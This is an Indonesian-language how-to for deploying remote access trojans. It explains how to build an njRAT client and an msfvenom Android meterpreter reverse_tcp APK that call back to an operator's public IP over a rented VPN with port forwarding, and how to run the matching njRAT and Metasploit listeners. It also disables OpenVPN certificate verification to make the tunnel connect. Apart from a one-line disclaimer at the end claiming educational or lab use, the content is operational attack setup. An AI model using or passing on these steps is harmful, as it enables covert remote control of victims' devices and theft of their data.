# Dokumentasi Setup RAT via IP Public & VPN (Generic)

Dokumentasi ini mencakup panduan konfigurasi untuk menghubungkan **njRAT (Windows)** dan **Metasploit (Kali Linux)** menggunakan layanan IP Public Static dan VPN dari penyedia pihak ketiga.

## 📌 Informasi Jaringan & Kredensial (Template)
*   **Layanan:** [NAMA_PENYEDIA_VPN] (IP Public Static)
*   **Domain Server VPN:** `[SERVER_DOMAIN]` (Contoh: `vpn.domain-anda.com`)
*   **IP Public (TCP/UDP):** `[IP_PUBLIC]` (Contoh: `103.xxx.xxx.xxx`)
*   **Port Forwarding:** Public Port `[PUBLIC_PORT]` -> Local Port `[LOCAL_PORT]` (Protokol TCP)
*   **Akun VPN:** `[USERNAME_VPN]` (Password menyesuaikan dashboard)

---

## 🖥️ BAGIAN 1: Konfigurasi di Windows (njRAT)

### 1. Menghubungkan VPN (PPTP)
Windows mendukung VPN bawaan (PPTP) tanpa aplikasi tambahan.
1. Buka **Settings** > **Network & Internet** > **VPN** > **Add a VPN connection**.
2. Isi data berikut:
   *   **VPN provider:** Windows (built-in)
   *   **Connection name:** VPN Server
   *   **Server name:** `[SERVER_DOMAIN]`
   *   **VPN type:** Point to Point Tunneling Protocol (PPTP)
   *   **Username:** `[USERNAME_VPN]`
   *   **Password:** *(Sesuai dashboard penyedia VPN)*
3. Klik **Save** dan klik **Connect**. Pastikan status VPN menjadi *Connected*.

### 2. Setup Port Forwarding di Dashboard Penyedia VPN
1. Masuk ke menu pengaturan **IP Public Full Port** > **Access Port**.
2. Tambahkan rule baru: `Protocol: TCP`, `Public Port: [PUBLIC_PORT]`, `Local Port: [LOCAL_PORT]`, `VPN Account: [USERNAME_VPN]`.
3. *(Catatan: Status port akan berubah dari "Closed" menjadi "Open" saat njRAT Listener dinyalakan).*

### 3. Konfigurasi njRAT
*   **Di Menu Builder (Membuat File Target):**
    *   **Host/IP:** `[IP_PUBLIC]` (atau `[SERVER_DOMAIN]`)
    *   **Port:** `[PUBLIC_PORT]`
    *   Klik **Build**.
*   **Di Aplikasi njRAT Utama (Listener):**
    *   Isi kolom **Port** dengan `[LOCAL_PORT]`.
    *   Klik **Listen**.
    *   *Pastikan Windows Firewall mengizinkan `njRAT.exe` (Inbound Rules).*

---

## 🐧 BAGIAN 2: Konfigurasi di Kali Linux / Ubuntu (Metasploit)

### 1. Menghubungkan VPN (OpenVPN)
Penyedia VPN menyediakan file `.ovpn`. Karena OpenVPN versi baru di Kali Linux sangat ketat terhadap format lama, ikuti langkah *patching* file `.ovpn` ini:

1. Unduh file konfigurasi (misal: `[NAMA_FILE].ovpn`).
2. Buka terminal dan edit file tersebut: `nano [NAMA_FILE].ovpn`
3. **Lakukan perbaikan berikut pada file (PENTING):**
   *   Hapus atau beri komentar (`#`) pada baris **`persist-key`** dan **`client-cert-not-required`**.
   *   Hapus atau beri komentar (`#`) pada baris **`remote-cert-tls server`**.
   *   Tambahkan baris berikut di bagian paling bawah file:
       ```text
       tls-cert-profile insecure
       disable-dco
       data-ciphers AES-128-CBC:AES-256-GCM:AES-128-GCM
       ```
4. Simpan (Ctrl+O, Enter, Ctrl+X).
5. Jalankan OpenVPN:
   ```bash
   sudo openvpn --config [NAMA_FILE].ovpn
   ```
   *(Biarkan terminal ini berjalan. Jika berhasil akan muncul tulisan `Initialization Sequence Completed`).*

### 2. Generate Payload Android (msfvenom)
Buka terminal baru di Kali:
```bash
msfvenom -p android/meterpreter/reverse_tcp LHOST=[IP_PUBLIC] LPORT=[PUBLIC_PORT] -o aplikasi_android.apk
```
*(Gunakan IP Public dan Public Port penyedia VPN).*

### 3. Jalankan Handler Metasploit
Buka `msfconsole` di terminal baru:
```bash
msfconsole
use exploit/multi/handler
set PAYLOAD android/meterpreter/reverse_tcp
set LHOST 0.0.0.0
set LPORT [LOCAL_PORT]
exploit
```
*(Gunakan Local Port agar sesuai dengan Port Forwarding penyedia VPN).*

---

## 🛠️ BAGIAN 3: Kendala & Solusi yang Berhasil Ditangani

Selama proses setup, terdapat beberapa kendala teknis yang berhasil dipecahkan:

| Kendala | Penyebab | Solusi |
| :--- | :--- | :--- |
| **OpenVPN: `Exiting due to fatal error`** | OpenVPN 2.7.5 (Kali) menolak perintah usang di file `.ovpn` | Menghapus opsi `persist-key` dan `client-cert-not-required` dari file `.ovpn`. |
| **OpenVPN: `VERIFY KU ERROR`** | Sertifikat server penyedia VPN tidak memiliki *Key Usage extension* (standar OpenSSL 3.x). | Menambahkan `tls-cert-profile insecure` dan menghapus validasi `remote-cert-tls server` di file `.ovpn`. |
| **OpenVPN: `Connection reset, restarting`** | Fitur *Data Channel Offload (DCO)* di Kali bentrok dengan server, dan algoritma *Cipher* tidak cocok. | Menambahkan `disable-dco` dan mendefinisikan `data-ciphers AES-128-CBC:AES-256-GCM:AES-128-GCM`. |
| **VPN PPTP di Kali sering terputus** | PPTP menggunakan protokol GRE yang rentan *drop* karena ukuran paket (MTU) tidak cocok. | Menurunkan nilai MTU interface (`sudo ifconfig wlan0 mtu 1400`). *Disarankan tetap pakai OpenVPN yang lebih stabil.* |
| **Port Status "Closed" di Dashboard** | Tidak ada aplikasi di komputer yang mendengarkan (*Listen*) port lokal tersebut. | Status akan otomatis menjadi **Open** saat Metasploit/njRAT dijalankan di port lokal. |
| **LHOST Validation Failed di MSFvenom** | `msfvenom` gagal me-resolve hostname panjang. | Selalu gunakan **IP Public** langsung di parameter `LHOST`. |

---
*Disclaimer: Dokumentasi ini dibuat untuk keperluan edukasi, pengujian penetrasi (lab), dan penelitian keamanan siber.*
